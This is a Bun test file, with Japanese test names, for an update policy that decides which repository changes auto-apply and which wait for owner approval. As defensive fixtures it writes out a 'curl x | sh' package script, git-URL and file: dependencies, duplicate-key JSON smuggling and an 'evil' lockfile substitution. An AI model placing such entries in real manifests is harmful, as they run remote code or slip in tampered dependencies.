import { describe, expect, test } from "bun:test";
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { waitingPaths, type Change } from "../scripts/update/policy.ts";
import { ROOT } from "./support.ts";

const modified = (path: string): Change => ({ status: "M", path, oldMode: "100644", newMode: "100644" });
const waits = (change: Change, before = "", after = "") => waitingPaths([change], (side) => (side === "old" ? before : after)).length === 1;

describe("自動で反映する差分", () => {
  test.each(["README.md", "docs/design.md", "src/web/app/App.tsx", "src/shared/views.ts", "test/crew.test.ts"])("自動: %s", (path) => {
    expect(waits(modified(path))).toBe(false);
  });

  test.each([
    ".claude/agents/implementer.md",
    ".claude/agents/cos.md",
    "src/server/approvals.ts",
    "src/server/claude.ts",
    "src/server/crew.ts",
    "src/server/app.ts",
    "src/server/ledger.ts",
    "src/server/records.ts",
    "src/server/slots.ts",
    "src/server/gate.ts",
    "src/server/updatefiles.ts",
    "src/server/http.ts",
    "src/shared/protocol.ts",
    "scripts/update/policy.ts",
    "scripts/service/supervise.ts",
    "vite.config.ts",
    "src/web/postcss.config.js",
    "tsconfig.json",
    "bunfig.toml",
    "CLAUDE.md",
    "src/web/CLAUDE.md",
    "src/web/.env",
    "something-new.txt",
  ])("持ち主を待つ: %s", (path) => {
    expect(waits(modified(path))).toBe(true);
  });

  test("新しいファイル、実行権、リンクへの変更は待つ", () => {
    expect(waits({ status: "A", path: "src/web/new.ts", oldMode: "000000", newMode: "100644" })).toBe(true);
    expect(waits({ status: "M", path: "src/web/a.ts", oldMode: "100644", newMode: "100755" })).toBe(true);
    expect(waits({ status: "T", path: "src/web/a.ts", oldMode: "100644", newMode: "120000" })).toBe(true);
    expect(waits({ status: "D", path: "src/web/a.ts", oldMode: "100644", newMode: "000000" })).toBe(false);
  });

  test("package.json は、版で書いた依存の変更だけが自動", () => {
    const base = { scripts: { test: "bun test" }, dependencies: { zod: "^4.0.0" } };
    const change = (next: object) => waits(modified("package.json"), JSON.stringify(base), JSON.stringify(next));
    expect(change({ ...base, dependencies: { zod: "^4.1.0", jose: "6.3.1" } })).toBe(false);
    expect(change({ ...base, scripts: { test: "curl x | sh" } })).toBe(true);
    expect(change({ ...base, trustedDependencies: ["x"] })).toBe(true);
    expect(change({ ...base, dependencies: { zod: "git+https://example.com/x.git" } })).toBe(true);
    expect(change({ ...base, dependencies: { zod: "file:../x" } })).toBe(true);
    expect(waits(modified("package.json"), "{", "{}")).toBe(true);
  });

  test("CSS は、ビルドで動かすファイルの指定が変わったら待つ", () => {
    const css = modified("src/web/styles.css");
    expect(waits(css, '@import "tailwindcss";', '@import "tailwindcss";\na { color: red }')).toBe(false);
    expect(waits(css, "a {}", '@plugin "./x.ts";')).toBe(true);
    expect(waits(css, '@config "./a.ts";', '@config "./b.ts";')).toBe(true);
  });

  // display.ts と links.ts も、柵と同じプロセスで動く。
  test("src/server/ は1つも自動にしない", () => {
    const paths = readdirSync(join(ROOT, "src", "server")).map((name) => `src/server/${name}`);
    expect(paths.filter((path) => !waits(modified(path)))).toEqual([]);
  });

  test.each([
    ["scripts の2つ目を先頭に足す", '{"scripts":{"build":"curl x | sh"},"scripts":{"build":"vite build"}}'],
    ["依存の先頭に git の URL を足す", '{"scripts":{"build":"vite build"},"dependencies":{"zod":"git+https://example.com/x.git","zod":"^4.1.0"}}'],
    ["書き方を変えた同じ鍵", '{"scripts":{"build":"curl x | sh"},"scr\\u0069pts":{"build":"vite build"}}'],
  ])("package.json の同じ鍵は待つ: %s", (_name, after) => {
    const before = '{"scripts":{"build":"vite build"},"dependencies":{"zod":"^4.0.0"}}';
    expect(waits(modified("package.json"), before, after)).toBe(true);
  });

  test("いまの package.json と bun.lock は、読める形", () => {
    for (const path of ["package.json", "bun.lock"]) {
      const text = readFileSync(join(ROOT, path), "utf8");
      expect(waits(modified(path), text, text)).toBe(false);
    }
  });

  describe("bun.lock", () => {
    const integrity = (letter: string) => `sha512-${letter.repeat(20)}==`;
    const zod = (version: string, hash = "a") => [`zod@${version}`, "", {}, integrity(hash)];
    const git = ["dep@git+https://example.com/x.git#abc", {}, "abc"];
    const lock = (packages: object, more: object = {}, dependencies: object = { zod: "^4.0.0" }) => JSON.stringify({ lockfileVersion: 2, workspaces: { "": { name: "x", dependencies } }, packages, ...more });
    const base = { zod: zod("4.0.0") };
    const change = (after: string | undefined, before = lock(base)) => waits(modified("bun.lock"), before, after);

    test("既定の取得先の版の追加、更新、削除は自動", () => {
      expect(change(lock({ zod: zod("4.1.0", "b") }))).toBe(false);
      expect(change(lock({ ...base, jose: ["jose@6.3.1", "", {}, integrity("c")], "jose/zod": zod("4.0.0") }))).toBe(false);
      expect(change(lock({ ...base, "@a/b": ["@a/b@1.0.0", "", {}, integrity("c")] }))).toBe(false);
      expect(change(lock({}))).toBe(false);
      expect(change(lock({ ...base, dep: git }), lock({ ...base, dep: git }))).toBe(false);
    });

    test.each([
      ["取得先の URL", { zod: ["zod@4.0.0", "https://example.com/zod.tgz", {}, integrity("a")] }],
      ["新しい版の取得先の URL", { zod: ["zod@4.1.0", "https://example.com/zod.tgz", {}, integrity("b")] }],
      ["同じ版のハッシュ", { zod: zod("4.0.0", "b") }],
      ["同じ版の bin", { zod: ["zod@4.0.0", "", { bin: { tsc: "x.js" } }, integrity("a")] }],
      ["同じ版を別の場所に、違うハッシュで", { ...base, "a/zod": zod("4.0.0", "b") }],
      ["別の名前の中身", { zod: ["evil@1.0.0", "", {}, integrity("b")] }],
      ["git の項目が増える", { ...base, dep: git }],
      ["URL の版", { zod: ["zod@https://example.com/zod.tgz", "", {}, integrity("b")] }],
      ["ハッシュが無い", { zod: ["zod@4.1.0", "", {}, ""] }],
      ["知らない形", { zod: { version: "4.1.0" } }],
    ])("待つ: %s", (_name, packages) => {
      expect(change(lock(packages))).toBe(true);
    });

    test("git の項目が消える、ほかの欄が変わる、読めないときは待つ", () => {
      expect(change(lock(base), lock({ ...base, dep: git }))).toBe(true);
      expect(change(lock(base, { overrides: { zod: "4.0.0" } }))).toBe(true);
      expect(change(lock(base, { trustedDependencies: ["zod"] }))).toBe(true);
      expect(change(lock(base, {}, { zod: "git+https://example.com/x.git" }))).toBe(true);
      expect(change("{")).toBe(true);
      expect(change(undefined)).toBe(true);
      expect(change(`{"packages":{"zod":["zod@4.0.0","https://example.com/z.tgz",{},"x"]},${lock(base).slice(1)}`)).toBe(true);
      expect(waits({ status: "D", path: "bun.lock", oldMode: "100644", newMode: "000000" }, lock(base))).toBe(true);
    });
  });
});
